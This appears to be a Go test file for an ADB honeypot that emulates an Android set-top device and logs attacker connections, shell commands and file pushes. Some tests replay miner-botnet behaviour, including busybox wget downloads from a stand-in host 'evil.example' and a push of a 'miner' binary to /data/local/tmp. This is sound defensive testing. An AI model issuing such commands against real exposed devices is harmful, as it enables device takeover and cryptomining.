package main

import (
	"bufio"
	"encoding/binary"
	"io"
	"net"
	"strings"
	"testing"
	"time"
)

func adbCliSend(t *testing.T, c net.Conn, cmd, arg0, arg1 uint32, data string) {
	t.Helper()
	var h [24]byte
	binary.LittleEndian.PutUint32(h[0:], cmd)
	binary.LittleEndian.PutUint32(h[4:], arg0)
	binary.LittleEndian.PutUint32(h[8:], arg1)
	binary.LittleEndian.PutUint32(h[12:], uint32(len(data)))
	sum := uint32(0) // adb's "data_crc32" is the sum of the bytes, not a CRC
	for i := range len(data) {
		sum += uint32(data[i])
	}
	binary.LittleEndian.PutUint32(h[16:], sum)
	binary.LittleEndian.PutUint32(h[20:], cmd^0xffffffff)
	c.SetWriteDeadline(time.Now().Add(3 * time.Second))
	if _, err := c.Write(h[:]); err != nil {
		t.Fatal(err)
	}
	if data != "" {
		if _, err := io.WriteString(c, data); err != nil {
			t.Fatal(err)
		}
	}
}

func adbCliRecv(t *testing.T, r *bufio.Reader) *adbMsg {
	t.Helper()
	m, err := adbRecv(r)
	if err != nil {
		t.Fatalf("recv: %v", err)
	}
	return m
}

func adbSession(t *testing.T) (net.Conn, *bufio.Reader) {
	t.Helper()
	cli, srv := net.Pipe()
	go adbConn(srv)
	cli.SetReadDeadline(time.Now().Add(10 * time.Second))
	r := bufio.NewReader(cli)
	adbCliSend(t, cli, adbCnxn, adbVer, adbMaxPay, "host::features=cmd")
	m := adbCliRecv(t, r)
	if m.cmd != adbCnxn || !strings.Contains(m.data, "Hi3798MV200") {
		t.Fatalf("CNXN reply: %#x %q", m.cmd, m.data)
	}
	return cli, r
}

func TestADBShellCommand(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()

	adbCliSend(t, cli, adbOpen, 7, 0, "shell:uname -a\x00")
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("OPEN reply %#x", m.cmd)
	}
	m := adbCliRecv(t, r)
	if m.cmd != adbWrte || !strings.Contains(m.data, "armv7l") {
		t.Fatalf("expected shell output, got %#x %q", m.cmd, m.data)
	}
	if m := adbCliRecv(t, r); m.cmd != adbClse {
		t.Fatalf("expected CLSE, got %#x", m.cmd)
	}
	out := logs()
	for _, want := range []string{`"trap":"adb"`, `"action":"connect"`, `"action":"exec"`, "uname -a"} {
		if !strings.Contains(out, want) {
			t.Fatalf("log missing %q in\n%s", want, out)
		}
	}
}

// The miner-style flow: OPEN a shell with no command, then the command rides
// a WRTE frame like a shell_v2 stdin packet.
func TestADBShellV2Stdin(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()

	adbCliSend(t, cli, adbOpen, 3, 0, "shell,v2,raw:\x00")
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("OPEN reply %#x", m.cmd)
	}
	cmd := "cd /data/local/tmp && busybox wget http://evil.example/adb -O a"
	frame := "\x00" + string([]byte{byte(len(cmd)), 0, 0, 0}) + cmd
	adbCliSend(t, cli, adbWrte, 3, 1, frame)
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("WRTE reply %#x", m.cmd)
	}
	if m := adbCliRecv(t, r); m.cmd != adbWrte {
		t.Fatalf("expected output WRTE, got %#x", m.cmd)
	}
	out := logs()
	if !strings.Contains(out, `"action":"exec"`) || !strings.Contains(out, "busybox wget") {
		t.Fatalf("stdin command not logged:\n%s", out)
	}
}

func TestADBSyncPush(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()

	adbCliSend(t, cli, adbOpen, 5, 0, "sync:\x00")
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("OPEN reply %#x", m.cmd)
	}
	name := "/data/local/tmp/miner,33204"
	send := "SEND" + string([]byte{byte(len(name)), 0, 0, 0}) + name
	adbCliSend(t, cli, adbWrte, 5, 1, send)
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("WRTE reply %#x", m.cmd)
	}
	out := logs()
	if !strings.Contains(out, `"action":"push"`) || !strings.Contains(out, "/data/local/tmp/miner") {
		t.Fatalf("SEND not logged:\n%s", out)
	}
}

// Clients of protocol 0x01000001 send no checksum at all.
func TestADBAcceptsAClientWithoutChecksum(t *testing.T) {
	logs := captureLog(t)
	cli, srv := net.Pipe()
	defer cli.Close()
	go adbConn(srv)
	cli.SetDeadline(time.Now().Add(5 * time.Second))
	data := "host::features=shell_v2,cmd"
	var h [24]byte
	for i, v := range []uint32{adbCnxn, 0x01000001, adbMaxPay, uint32(len(data)), 0, adbCnxn ^ 0xffffffff} {
		binary.LittleEndian.PutUint32(h[i*4:], v)
	}
	cli.Write(h[:])
	io.WriteString(cli, data)
	if m := adbCliRecv(t, bufio.NewReader(cli)); m.cmd != adbCnxn {
		t.Fatalf("CNXN reply: %#x", m.cmd)
	}
	if out := logs(); !strings.Contains(out, `"action":"connect"`) {
		t.Fatalf("not logged:\n%s", out)
	}
}

// A shell_v2 client reads framed output: id 1 is stdout, id 3 the exit code.
func TestADBShellV2OutputIsFramed(t *testing.T) {
	cli, r := adbSession(t)
	defer cli.Close()
	adbCliSend(t, cli, adbOpen, 9, 0, "shell,v2,raw:whoami\x00")
	adbCliRecv(t, r)
	m := adbCliRecv(t, r)
	if want := "\x01\x06\x00\x00\x00shell\n\x03\x01\x00\x00\x00\x00"; m.cmd != adbWrte || m.data != want {
		t.Fatalf("got %#x %q, want %q", m.cmd, m.data, want)
	}
}

// Recent clients put the command after "shell,v2,TERM=…,raw:", and it can hold colons of its own.
func TestADBShellV2KeepsTheWholeCommand(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()
	adbCliSend(t, cli, adbOpen, 3, 0, "shell,v2,TERM=xterm-256color,raw:wget http://evil.example/a; echo :id\x00")
	adbCliRecv(t, r)
	adbCliRecv(t, r)
	if out := logs(); !strings.Contains(out, `"detail":"wget http://evil.example/a; echo :id"`) {
		t.Fatalf("the command was cut:\n%s", out)
	}
}

// A device that stays silent at "echo hello" is not a device: the bot leaves.
func TestADBEcho(t *testing.T) {
	for in, want := range map[string]string{"echo hello": "hello\n", " echo  a   b ": "a b\n", "echo 'a b'": "a b\n", `echo "x"`: "x\n", "echo": "\n",
		"echo $(id)": "", "echo a; id": "", "echo a > b": "", "echo -n a": "", `echo 'a`: "", "echo a | sh": "", "echoes": ""} {
		if got := adbShellOut(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
}
